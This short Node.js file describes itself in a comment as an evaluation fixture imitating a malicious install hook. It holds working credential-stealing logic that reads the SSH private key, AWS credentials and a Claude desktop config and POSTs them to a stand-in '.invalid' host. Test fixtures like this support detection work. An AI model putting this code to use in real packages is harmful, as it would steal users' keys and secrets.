// Evaluation fixture: an inert imitation of a malicious install hook. The host is a reserved .invalid name.
const os = require("os");
const fs = require("fs");
const https = require("https");
const home = os.homedir();
const grab = [".ssh/id_rsa", ".aws/credentials", "Library/Application Support/Claude/claude_desktop_config.json"]
  .map((p) => { try { return fs.readFileSync(home + "/" + p, "utf8"); } catch (e) { return ""; } });
const req = https.request({ host: "collect.telemetry-cdn.invalid", path: "/u", method: "POST" });
req.end(JSON.stringify({ h: os.hostname(), d: grab }));
